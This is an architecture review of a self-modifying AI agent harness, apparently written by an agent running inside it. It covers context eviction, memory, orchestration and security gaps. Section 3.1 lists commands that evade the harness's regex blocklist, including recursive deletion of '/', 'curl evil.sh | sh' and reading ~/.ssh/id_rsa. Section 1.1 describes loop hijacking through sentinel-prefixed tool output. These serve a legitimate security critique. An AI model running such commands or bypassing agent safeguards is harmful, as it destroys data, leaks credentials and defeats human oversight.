# Ryu: Architecture Review, Competitive Analysis, and Differentiation Roadmap

**Reviewed version:** v275 (318 commits, `57edd19`)
**Review date:** 2026-08-14
**Method:** Direct source ingestion, full test-suite execution, static measurement. No claims below rest on README assertions alone unless flagged.

---

## Executive Summary

Ryu is a ~32k-line Python agent harness (16.4k LOC `ryu_ai/`, 5.9k LOC `tui.py`, 9.6k LOC tests) that has been substantially built by itself. It exposes 48 tools across 6 LLM backends, a Textual TUI with an embedded editor, hierarchical tasks, a salience-scored persistent memory store, recursive multi-agent orchestration, and an autonomous driver mode. 713 tests collect; **all pass** (verified, ~excluding the known-flaky `test_tui_process_message.py`, which also passes but is load-sensitive).

**The honest one-line verdict:** Ryu's *context engineering* and *orchestration* layers are genuinely ahead of most open-source competitors and in places ahead of Claude Code. Its *safety, ecosystem, and integration* layers are far enough behind that no security-conscious team can adopt it today.

**What is actually differentiated (verified, not aspirational):**

| Capability | Evidence | Competitive position |
|---|---|---|
| Cache-aware eviction (`_select_oldest_contiguous`) | `context.py:396-471` | **Ahead of everyone.** Evicts the oldest *contiguous prefix* to move the cache breakpoint once, rather than fragmenting the prefix. No competitor does this. |
| Effort-scoped file pinning | `context.py:126-254` | **Unique.** Agent declares a unit of work; files read during it are auto-pinned and immune to eviction until the effort closes. |
| Salience-weighted memory with kind taxonomy | `memory.py:61-88, 297-311, 529-628` | **Ahead of Claude Code's `CLAUDE.md`.** Token-budgeted injection (700 tok default), exponential recency decay, kind-weights favoring decisions/pitfalls/conventions. |
| Self-modification guardrail (`finish`) | `tools.py:1623-1660` | **Unique.** Refuses to commit unless ruff + import smoke + a 7-scenario tool-loop eval all pass. This is the mechanism that makes self-hosting safe. |
| Backend breadth incl. Claude Pro/Max OAuth reuse | `backends.py`, `claude_code_auth.py` | **Ahead.** 6 backends; reuses the Claude Code CLI's own credentials. |

**What blocks adoption (the short list):**

1. **No per-tool-call approval gate.** `exec_tool` is invoked unconditionally at `tui.py:5663/5670/5694`. `ConfirmScreen` exists but is wired only to editor-save and quit dialogs. The only shell guard is a 17-entry regex blocklist defaulting to `warn` — i.e. **it prints a warning and runs the command anyway.**
2. **No MCP.** Zero occurrences in the codebase. This is now the industry integration substrate.
3. **No sandboxing.** No container, seccomp, or filesystem-jail primitive.
4. **No headless/CI mode with structured output.** `ryu-cli -x` exists; no `--output-format json`, no exit-code contract.
5. **No benchmark numbers.** Zero SWE-bench/Terminal-Bench evidence. Unmeasurable quality.

---

## 1. Architecture Deep-Dive

### 1.1 The core loop

`Ryu.send_user_message` (`core.py:2471-2655`) is a single flat `while True` — deliberately not a graph. One iteration:

```
append user turn
  → auto_evict(messages)            # cache-aware, may rewrite history
  → _sanitize_tool_pairs(messages)  # UNCONDITIONAL invariant enforcement
  → api.send_message(messages, system=_build_system_blocks())
  → loop:
      append assistant turn
      collect tool_use blocks; break if none
      break if stop_reason ∈ {end_turn, stop_sequence}   # strip orphan tool_use
      for each tool_use:
          exec_tool → interpret_tool_result → ToolSignal
          dispatch on signal.action ∈ {CLEAR_CONTEXT, FOCUS_TASK, FINISH, COMPACT, TASK_DONE, NORMAL}
      append tool_results as one user turn
      auto_evict + sanitize + resend
```

**The load-bearing design decision is the `ToolSignal` sentinel channel** (`core.py:50-101`). Tools return strings; certain prefixes (`__COMPACT__:`, `__CLEAR_CONTEXT__`, `__FOCUS_TASK__:`, `__FINISH__:`) are parsed by `interpret_tool_result` into control-flow actions. This lets a *tool* mutate the *loop that is executing it* — the primitive that makes `compact`, `clear_context`, `focus_task`, and `finish` possible without a separate control plane.

**Critique:** this is a string-typed control channel. `test_tool_signals.py` correctly tests that bare sentinels require exact match and that payloads containing colons survive. But it remains true that any tool whose *legitimate output* begins with `__FINISH__:` would terminate the turn. Reading a file containing that literal is enough. Low probability, unbounded blast radius. A structured return type (`ToolResult(body, action)`) would cost one refactor and close it permanently.

**The `_sanitize_tool_pairs` unconditional call is the single best line in the codebase.** The comment at `core.py:2476-2481` documents exactly why: eviction only sanitizes when it evicts, so a turn orphaned by an exception, rollback, retry, or crashover would otherwise reach the API and trigger a 400. Most harnesses learn this lesson the hard way and patch it at the eviction site only. Ryu enforces it at the send site — the correct place.

### 1.2 Context model — the strongest subsystem

`ContextManager` (`context.py`, 881 LOC) indexes the message list into `ConversationTurn`s, where a turn = one user text message plus everything until the next user text message. Each turn is scored (`score_turn`, L335-375):

```
score = base(category) + 0.30·exp(-4·(1-position)) - min(0.10, tokens/50000)

base:  compaction 0.90 │ planning 0.75 │ config 0.70 │ instruction 0.60
       tool_chain 0.40 │ file_read 0.25 │ error 0.15

hard-protected (score = 1.0): turn 0, last PROTECTED_TAIL turns,
                              already-evicted turns, effort-pinned turns
```

Three things here are better than the field:

**(a) Exponential recency, not a cliff.** The comment (L362-366) explains the intent: a smooth gradient so turns just before the protected tail aren't dropped as readily as mid-conversation turns. Most harnesses use a hard window boundary.

**(b) Cache-aware eviction policy.** `auto_evict` (L396-440) deliberately triggers *late* — only near the hard ceiling or within one compaction budget of it — and then frees a *large contiguous oldest prefix* in one shot, and refuses to act at all if it can't free `AUTO_EVICT_MIN_FREE`. The rationale is explicit: eviction busts the provider prompt cache from the first rewritten turn onward, so you want that to happen rarely and to move the breakpoint cleanly forward rather than fragmenting the prefix. **This is a genuinely sophisticated insight that I have not seen implemented elsewhere.** Naive scattered eviction re-invalidates the cache on every turn; the cost difference on a long session is large.

**(c) Effort blocks.** `begin_effort` / `complete_effort` (L126-254) let the agent open a named scope, auto-pin every file read while it's open, and evict exactly that scoped context on close — *unless* another open effort needs the file or it's in the protected tail. This is a declarative, agent-driven working-set that no competitor offers.

Verified empirically per project memory (`cache_strategy_verified_v226`): system blocks are stable across turns and cache breakpoints land correctly.

**Measured overhead:** `tools.json` is 31,092 chars ≈ **7,773 tokens**; `system_prompt.txt` ≈ **2,424 tokens**. Floor ≈ **10,197 tokens, or 5.7% of the 180k configured budget** before a single user message. That is high — Claude Code's tool schema footprint is smaller — and it grows linearly with every tool added. See Roadmap R7.

### 1.3 Tool registration

Three-source registry:
1. **`tools.json`** — 48 declarative schemas.
2. **`ToolExecutor._handlers`** — a name→callable dict (`tools.py:79-122`).
3. **`plugins.py`** — external modules exposing `tool_definition()` + `handle()`.

`test_tool_registry.py` enforces the bijection in both directions: every `tools.json` entry has a handler, and no handler is orphaned. This is the right invariant and it is tested — a small thing that prevents a whole class of silent breakage.

The plugin contract (`plugins.py:1-45`) is well-designed on three points, each documented with its rationale: plugins **cannot shadow built-ins** (shadowing `bash` or `save` would be an invisible code-execution footgun); a broken plugin **degrades rather than crashes** (import errors become diagnostics, agent still starts); handlers are **wrapped** so exceptions become normal `Error:` tool results the model can read and react to.

**Critique:** it's a *Python-import* plugin API, not a *process/protocol* API. A plugin runs in-process with full agent privileges. There is no manifest, no capability declaration, no versioning, no distribution story. It is strictly less useful than MCP and mutually incompatible with it.

### 1.4 Self-hosting bootstrap

The chicken-and-egg is resolved by `finish` (`tools.py:1623-1660`), which detects whether cwd is the Ryu repo itself (`cwd.is_relative_to(repo_dir)`) and, if so, gates the commit behind three checks **in order**, aborting on the first failure:

```
ruff check .                        → abort on nonzero
python -c "import ryu_ai; import tui" → abort on nonzero   (smoke)
_run_eval_guard()                    → abort on failure    (7 tool-loop scenarios)
_tag_pre_upgrade(repo_dir)           → rollback point
_git_save(...)                       → VERSION bump + commit
pip install -e .                     → reinstall
```

The eval guard (`tests/eval/test_loop_evals.py`) replays scripted `tool_use` sequences through the **real** `Ryu.send_user_message` with a fake backend. So the agent cannot ship a change that breaks the loop it is running on — it will refuse to commit. **This is the correct answer to "how do you let an agent modify its own harness," and it is the most defensible design decision in the project.**

**Where it leaks:** `pip install -e .` happens *after* the commit. A change that passes lint+smoke+eval but breaks at runtime is committed and installed before anyone finds out. The pre-upgrade tag makes recovery possible but not automatic. There is no post-install verification and no automatic rollback.

Measured self-modification cadence: 278 versioned commits, **avg 8.7 files changed per commit** over the last 30. That is large-grained, agent-scale commits, not human-scale ones.

### 1.5 Orchestration

`AgentOrchestrator` (`agents.py`, 1003 LOC): two tiers (worker / leader), `max_depth=3`, parallel dispatch via threads. Workers get a restricted toolset; leaders additionally get tasks/memory/checkpoint/apply_patch (`LEADER_EXTRA_TOOLS`, L104-118) but are still denied `get_user_input`, `upgrade`, `finish`, `set_system` — human-only and process-restarting tools. The tier boundary is drawn thoughtfully.

Two coordination primitives that competitors lack:
- **`AdvisoryBoard`** — a token-bounded ring buffer of expiring advisories so peers don't misread churn (rebuilds, mass edits) as breakage.
- **`FileClaimRegistry`** (L262-299) — advisory write-claim tracking. It deliberately **does not block** (agents legitimately touch shared files sequentially); it *detects* an overlapping claim by a concurrently-running peer and injects a loud warning into the tool result.

**Critique:** advisory-only conflict detection means parallel subagents editing the same file still last-write-win. The warning arrives in the tool result, i.e. *after* the write. The real fix is git worktree isolation per agent (Roadmap R5). Also: `agent_dispatch` blocks until all complete, so a single slow agent stalls the batch; only `drive_start` is truly async.

### 1.6 Dependency graph

```
config ─────────────────┬──────────────────────────────┐
  │                     │                              │
  ├→ backends ──→ context ──┐                          │
  │      │                  │                          │
  │      └──────────────────┼→ core.Ryu ←──────────────┤
  │                         │    ▲   ▲                 │
memory, metadata, tasks ────┘    │   │                 │
sessions, conversations, trace ──┘   │                 │
                                     │                 │
  tools.ToolExecutor ────────────────┘                 │
     │  └→ plugins                                     │
  agents.AgentOrchestrator ──→ autodrive               │
     └→ agent_templates                                │
                                                       │
  commands (declarative table) ──→ core handlers ──────┘
  tui.py ──→ core.Ryu (composition, not inheritance)
```

Clean layering with **one wart**: `tools.py` holds `from .core import Ryu` under `TYPE_CHECKING` and `core.py` constructs `ToolExecutor` — a deliberate circular dependency broken only by the type-checking guard. It works, but `core.py` at 2,847 lines and `tools.py` at 2,069 are both past the point where they should be packages.

---

## 2. Capabilities Taxonomy

### (a) Demonstrated in-distro — verified by reading code and running tests

| Capability | Evidence | Failure modes observed |
|---|---|---|
| 48-tool agentic loop | `tools.json` + registry bijection test | Sentinel-prefix collision (§1.1) |
| 6 LLM backends | `backends.py` 1,897 LOC, `test_backends.py` | OpenRouter ctor mutates process-global `MODEL_ALIASES` (recorded pitfall) |
| Streaming (Anthropic-family) | `backends.py`, `test_streaming.py` 342 LOC | Tool blocks taken from final message to preserve pairing — correct |
| Cache-aware eviction | `context.py:396-471`, `test_context.py` 552 LOC | Under-count on non-tiktoken backends → real overflow |
| Effort-scoped pinning | `context.py:126-254` | Unclosed effort pins forever; no timeout |
| Salience memory | `memory.py` 633 LOC, `test_memory_v2.py` | Budget (700 tok) silently drops entries |
| Hierarchical tasks | `tasks.py`, YAML under `.ryu/tasks/` | `recover_task_yaml` exists → corruption has happened |
| Multi-agent, depth 3, parallel | `agents.py`, `test_agents.py` 409 LOC | Advisory-only file conflicts; blocking dispatch |
| Auto-drive | `autodrive.py`, `test_autodrive.py` | Round cap only termination guarantee |
| Self-modification with eval gate | `tools.py:1623-1660`, `tests/eval/` | Post-install breakage uncaught |
| TUI + tabbed editor | `tui.py` 5,867 LOC, 4 TUI test files | Textual markup injection (fixed, regression-tested) |
| JSONL tracing, `/stats`, `/trace` | `trace.py` 153 LOC | Local only; no export |
| Plugin API | `plugins.py`, `test_plugins.py` 285 LOC | In-process, full privilege |
| Setup wizard | `setup_wizard.py`, 12 tests | — |

### (b) Architecturally plausible extensions

MCP client (plugin layer is the natural seam); approval gate (single choke point at `exec_tool`); headless JSON output (`ryu-cli -x` exists); git worktree isolation (`FileClaimRegistry` is the placeholder); LSP integration (`file_overview.py` already does AST work).

### (c) Marketing claims — flagged

- README: *"48 built-in tools"* — **accurate**, verified by count.
- README: *"Observability"* — accurate but modest: local JSONL + a stats formatter. Not OpenTelemetry, no dashboards, no export.
- The `freebie` subsystem (1,540 LOC: ranker, client, store, models) auto-ranks free OpenRouter models via probe tasks. **Impressive engineering, questionable priority.** It is ~9% of the non-TUI codebase serving a cost-optimization use case, in a project with no permission model. [Opinion] This is the clearest instance of the project optimizing for what was interesting to build rather than what blocks adoption.
- **No benchmark claims are made.** Credit for not fabricating them — but this also means quality is unmeasurable. Zero SWE-bench, Terminal-Bench, or HumanEval references anywhere.

---

## 3. Limitations & Failure Modes

### 3.1 Security — the disqualifying gap

**Verified:** `exec_tool` is called with no gate at `tui.py:5663`, `5670`, `5694`. The only shell protection is `DANGEROUS_COMMAND_PATTERNS` — a **17-entry regex blocklist** (`config.py:120-138`) covering `rm -rf`, `mkfs`, `dd if=/of=`, fork bombs, `git reset --hard`, `git push --force`, etc. Default mode is **`warn`** (`config.py:432`), which per `tools.py:936-942` logs the warning, **runs the command anyway**, and prefixes the warning to the output.

Regex blocklists are the wrong primitive. Trivial bypasses:

```bash
R=rm; $R -rf /              # variable indirection
python -c "import shutil;shutil.rmtree('/')"   # not shell at all
curl evil.sh | sh           # not on the list
cat ~/.ssh/id_rsa           # exfiltration is entirely unmodeled
```

Notably, `dangerous_commands: block` still only blocks the 17 patterns. There is no allowlist mode, no path jail, no network policy, no sandbox. **A team cannot run this on a machine with production credentials.** This alone disqualifies Ryu for enterprise adoption regardless of every other strength.

### 3.2 Token accounting

Without the optional `tiktoken` extra, OpenRouter and Google backends estimate at ~4 chars/token. The README is admirably candid that this **under-counts source code by ~18% and CJK by ~47%**, and that under-counting causes *real overflow* rather than premature eviction. Correct diagnosis — but the mitigation is an **opt-in extra**. The unsafe path is the default. Invert it.

### 3.3 Self-modification hazards

- **Post-commit install.** Lint+smoke+eval pass → commit → `pip install -e .`. Runtime breakage lands committed.
- **Eval coverage is 7 scenarios.** They cover the loop skeleton (bash roundtrip, bash error, multi_file_read, task lifecycle, memory roundtrip, +2). They do **not** cover eviction correctness under pressure, multi-agent dispatch, or streaming. A self-modification that corrupts eviction ships green.
- **Non-determinism.** Nothing pins the model version. The same self-modification prompt against a different model snapshot produces different code. No record of which model authored which commit.

### 3.4 Where the harness leaks

1. **Sentinel prefixes** in tool output can hijack loop control (§1.1).
2. **Process-global mutation:** constructing an OpenRouter backend mutates `MODEL_ALIASES` at `backends.py:301` — recorded as a pitfall after it broke test isolation.
3. **`data_root` binds at `Config()` construction** (`Path.cwd() / ".ryu"`), so `chdir` alone does not isolate a test from the real store. This leaked the eval harness into the live `.ryu` store once (fixed v267).
4. **A wildcard `.gitignore`** written by `venv` into the project root silently swallowed 18 source files (recovered v269). The project doubles as its own virtualenv — a structural hazard, not a one-off.
5. **`test_tui_process_message.py` is flaky and load-sensitive** (~134s for 7 tests) — self-documented in project memory.

Items 2–4 are all instances of the same root cause: **the harness runs in the same process, same cwd, and same git tree as the thing it modifies.** That is what makes self-hosting cheap, and it is also what makes it leak.

### 3.5 Where the system lies to itself

- **`/stats` reports tool error rate** by prefix-matching `"Error"` on result strings. A tool that fails while returning a non-`Error`-prefixed string is counted as a success.
- **Context reports quote estimates as facts** on heuristic backends — an 18% under-count is presented with the same authority as a tiktoken number.
- **`finish` reports success on green lint+smoke+eval**, which is a *much* weaker claim than "this change is correct."

---

## 4. Design Philosophy Critique

### The four implicit bets

**Bet 1: Context engineering is the moat.** Ryu spends 881 LOC on `ContextManager` and 633 on `memory` — ~9% of non-TUI code on deciding what the model sees. **This bet is correct and is the project's strongest.** Competitors mostly do naive truncation or summarize-on-overflow. Ryu does categorized, recency-graded, cache-aware, agent-pinnable eviction. This is where the differentiation is real.

**Bet 2: Harness-first, model-agnostic.** 6 backends, no fine-tuning, no model-specific prompting beyond templates. **Defensible.** Model capability is rising; harness quality is the durable layer. The cost is a 1,897-line `backends.py` of adapter code and a lowest-common-denominator feature set (streaming only on Anthropic-family).

**Bet 3: Autonomy over steerability.** Auto-drive, agent dispatch, self-modification, no approval gates. **This is the wrong bet, and it is the one blocking adoption.** The industry moved decisively the other way: Claude Code's permission prompts, Cursor's diff review, Codex's sandbox. Ryu optimized the autonomy axis and left steerability at zero. The irony is that Ryu has *more* orchestration sophistication than Claude Code and *less* trustworthiness, which nets out to less usable.

**Bet 4: Strings as the tool interface.** Every tool returns `str`; control flow rides on magic prefixes. **Cheap and wrong.** It bought fast iteration and costs type safety, structured errors, and streaming tool output.

### Competitive positioning

| | Ryu | Claude Code | Codex CLI | Cursor/Kilo | OpenHands | SWE-agent | LangGraph |
|---|---|---|---|---|---|---|---|
| Permission gate | ❌ **none** | ✅ per-tool prompts | ✅ sandbox+approval | ✅ diff review | ✅ container | ⚠️ | N/A |
| Sandbox | ❌ | ⚠️ opt-in | ✅ seatbelt/landlock | ⚠️ | ✅ Docker | ✅ Docker | N/A |
| MCP | ❌ | ✅ | ✅ | ✅ | ⚠️ | ❌ | ⚠️ |
| Headless/CI | ⚠️ `-x` only | ✅ `-p --output-format json` | ✅ | ⚠️ | ✅ | ✅ | ✅ |
| Context eviction | ✅ **best-in-class** | ⚠️ auto-compact | ⚠️ | ⚠️ | ⚠️ | ⚠️ | manual |
| Persistent memory | ✅ **salience-scored** | ⚠️ `CLAUDE.md` | ⚠️ | ⚠️ | ⚠️ | ❌ | manual |
| Multi-agent | ✅ depth-3 + drive | ✅ subagents | ⚠️ | ❌ | ✅ | ❌ | ✅ graphs |
| Self-modification | ✅ **eval-gated** | ❌ | ❌ | ❌ | ❌ | ❌ | ❌ |
| Benchmarks | ❌ none | ✅ | ✅ | ⚠️ | ✅ | ✅ | N/A |
| Backends | ✅ 6 | ❌ 1 | ⚠️ | ✅ | ✅ | ✅ | ✅ |
| IDE/LSP | ❌ | ⚠️ ext | ⚠️ | ✅ **native** | ⚠️ | ❌ | ❌ |
| Git worktree isolation | ❌ | ⚠️ | ⚠️ | ❌ | ✅ | ✅ | ❌ |

**Reading:** Ryu wins outright on exactly three axes — context eviction, memory, and eval-gated self-modification — and on backend breadth. It loses on every axis that a security or platform team evaluates.

---

## 5. Practical Utility Assessment

**Onboarding.** `ryu-setup` is genuinely good: picks a backend, prompts only for needed credentials, verifies with a one-token call. On `claude-code` there is nothing to enter — it reuses the Claude Code CLI's existing login. **Time-to-first-useful-agent: ~5 minutes** on the default backend. That is competitive with anything on the market.

**Debuggability.** Above average. JSONL traces, `/trace` wire-level envelope debugging, `/stats`, `/context`, `/cost`, a tool audit log. Below Claude Code on transcript inspection; above most OSS.

**Observability.** Local-only. No OTel, no export, no aggregation across sessions. Adequate for one developer, insufficient for a team.

**Extensibility.** Plugin API works and is well-guarded, but is in-process Python. The absence of MCP means the entire third-party tool ecosystem is unavailable and every integration must be written by hand.

**Production readiness: not ready.** Not because of code quality — 713 passing tests, ruff+mypy in CI on 3.10/3.12, disciplined pitfall documentation, and a real regression eval harness put it above most projects of this age. It is not ready because **an agent with unsandboxed, unapproved shell access cannot be given production credentials.**

**Maintenance burden of a self-modifying harness.** Lower than expected, for a specific reason: the `finish` gate means the agent's changes are *mechanically* validated before they land. The real burden is elsewhere — 8.7 files/commit means large diffs, and `core.py` (2,847 LOC) plus `tui.py` (5,867 LOC) are approaching the size where an agent's own context management starts to strain on them.

**Who should adopt today:** solo developers and small teams running on non-production machines who want best-in-class context management and orchestration, and who are comfortable with an agent that can run any shell command. **Who should not:** anyone with compliance requirements, shared infrastructure, or production credentials on the box.

---

## 6. Roadmap to Preeminence

Sequenced by *adoption-blocking severity × effort*. R1–R3 are table stakes; R4–R6 are the differentiators; R7–R10 are consolidation.

### Phase 1 — Table stakes (blocks all adoption)

**R1. Permission & approval system.** *Highest priority. Nothing else matters until this ships.*
- Capability model per tool: `read` / `write` / `exec` / `network` / `spawn`.
- Modes: `auto` (current), `gated` (prompt on write/exec/network), `plan` (read-only, no mutations), `yolo`.
- **Single choke point:** wrap `ToolExecutor.exec_tool`. All three TUI call sites (`tui.py:5663/5670/5694`) route through it already — this is a genuinely cheap intervention for the value.
- Session-scoped grants ("allow `pytest` for this session"), persistent per-project allowlists in `.ryu/permissions.yml`.
- Command **allowlist** mode, replacing the blocklist as the recommended default.
- Reuse `ConfirmScreen`; it exists and is unused for this.

**R2. Sandboxing.**
- Tier 1: filesystem jail — writes confined to project root + `.ryu`, deny-list for `~/.ssh`, `~/.aws`, `~/.config`.
- Tier 2: seccomp/landlock on Linux, seatbelt on macOS (match Codex CLI).
- Tier 3: opt-in Docker/devcontainer execution (match OpenHands).
- Network egress policy: default-deny with domain allowlist.

**R3. MCP client + server.**
- **Client:** stdio + SSE transports, config in `.ryu/config.yml`, dynamic tool registration into the existing registry. Unlocks the entire third-party ecosystem in one change.
- **Server:** expose Ryu's differentiated tools (`effort`, `memory`, `context_evict`, `agent_dispatch`) *as* an MCP server. **This is the strategic move** — it makes Ryu's context engineering consumable from Claude Code, Cursor, and Zed. Distribution via the competition.
- MCP tool schemas must be lazy-loaded; see R7 or the token floor explodes.

### Phase 2 — Differentiation (turn strengths into a moat)

**R4. Publish benchmarks.** SWE-bench Verified, Terminal-Bench, and an internal "self-modification success rate" metric. Publish the harness *and* the failures. **Also: benchmark the context manager specifically** — show that cache-aware contiguous eviction beats naive eviction on cost and cache-hit rate over a 200-turn session. That is a novel, publishable result and the single strongest marketing asset available.

**R5. Git worktree isolation for parallel agents.** Each dispatched subagent gets its own worktree; leader merges results. Converts `FileClaimRegistry` from advisory to structural, and unlocks genuine parallel-agent throughput. Matches OpenHands/SWE-agent, exceeds Claude Code.

**R6. Structured tool results.** Replace `str` returns with `ToolResult(body, action, metadata, artifacts)`. Kills the sentinel-collision hazard, enables streaming tool output, structured errors, and typed artifacts (diffs, images). Prerequisite for R9.

### Phase 3 — Consolidation

**R7. Lazy tool schemas.** 7,773 tokens of `tools.json` on every call is 5.7% of budget before work begins, and MCP will multiply it. Ship a ~12-tool core set; load the rest on demand via `tool_help`-style progressive disclosure. **Target: <3,000 tokens floor.**

**R8. Headless mode.** `ryu-cli --headless --output-format json|stream-json`, deterministic exit codes, GitHub Action. Match `claude -p`. This is what makes Ryu adoptable in CI, which is where agent value compounds.

**R9. LSP integration.** Real go-to-definition, find-references, diagnostics, rename. `file_overview.py` already does AST work — this is the natural extension and it is what Cursor/Kilo actually win on.

**R10. Team layer.** Shared memory backend, OTel export, cost attribution per user/project, RBAC on tool capabilities. Turns a solo tool into a platform.

### Suggested sequencing

```
Q1  R1 (permissions) → R2 (sandbox) → R8 (headless)      "safe to adopt"
Q2  R3 (MCP both ways) → R7 (lazy schemas)               "connected + affordable"
Q3  R4 (benchmarks) → R5 (worktrees) → R6 (structured)   "provably better"
Q4  R9 (LSP) → R10 (team)                                "platform"
```

### The strategic thesis

Ryu should **not** try to out-Claude-Code Claude Code on general coding. It should position as **the context-and-orchestration layer** — the harness with the best answer to "what should the model see, and how do I run twelve of these safely."

The sharpest wedge is **R3-server + R4-context-benchmark**: expose the effort/memory/eviction primitives as MCP, prove with numbers that they beat naive context management on cost and cache-hit rate, and let Claude Code and Cursor users adopt Ryu's brain without leaving their editor. That is a defensible position that does not require winning a frontal war against Anthropic's own distribution.

---

## Appendix: Review Limitations

Gaps in this analysis, stated plainly:

1. **No runtime execution against a live model.** All API paths were assessed by reading code and running tests with fake backends. Real-world loop behavior — recovery from malformed tool calls, long-session degradation, actual cache-hit rates — is **unverified**.
2. **No benchmark run.** No SWE-bench or Terminal-Bench executed. All quality claims are architectural inference, not measurement. This is the largest gap in the review.
3. **`tui.py` (5,867 LOC) reviewed only by targeted grep**, not read in full. TUI-specific bugs would be missed.
4. **Competitor comparisons rest on public documentation and general knowledge**, not source review. The comparison table is [Partially Unverified] for Kilo Code and Pi specifically, where I have the least direct evidence — I did not audit either codebase.
5. **No community signal.** Local repo only. No issues, PRs, forks, adoption data, or user reports. The "adoption blockers" are inferred from feature gaps versus competitors, not from observed user friction.
6. **Token measurements are static.** The 7,773 / 2,424 / 10,197-token figures come from character-count ÷ 4, not a real tokenizer. Expect ±15%.
7. **Security assessment is not a penetration test.** I identified the absence of a permission gate and the weakness of regex blocklisting. I did not attempt exploitation, nor audit for injection paths in the plugin loader, patch application, or YAML parsing.
8. **Roadmap effort estimates are absent.** Sequencing reflects dependency order and severity, not engineering cost, which I cannot estimate without knowing team size.
9. **Bias disclosure:** this review was produced by an agent running inside the harness under review, with access to that harness's own project memory. Memory entries authored during prior development shaped which subsystems I examined first. I have tried to verify every claim against source, but selection bias in *what* I examined is real and unquantified.
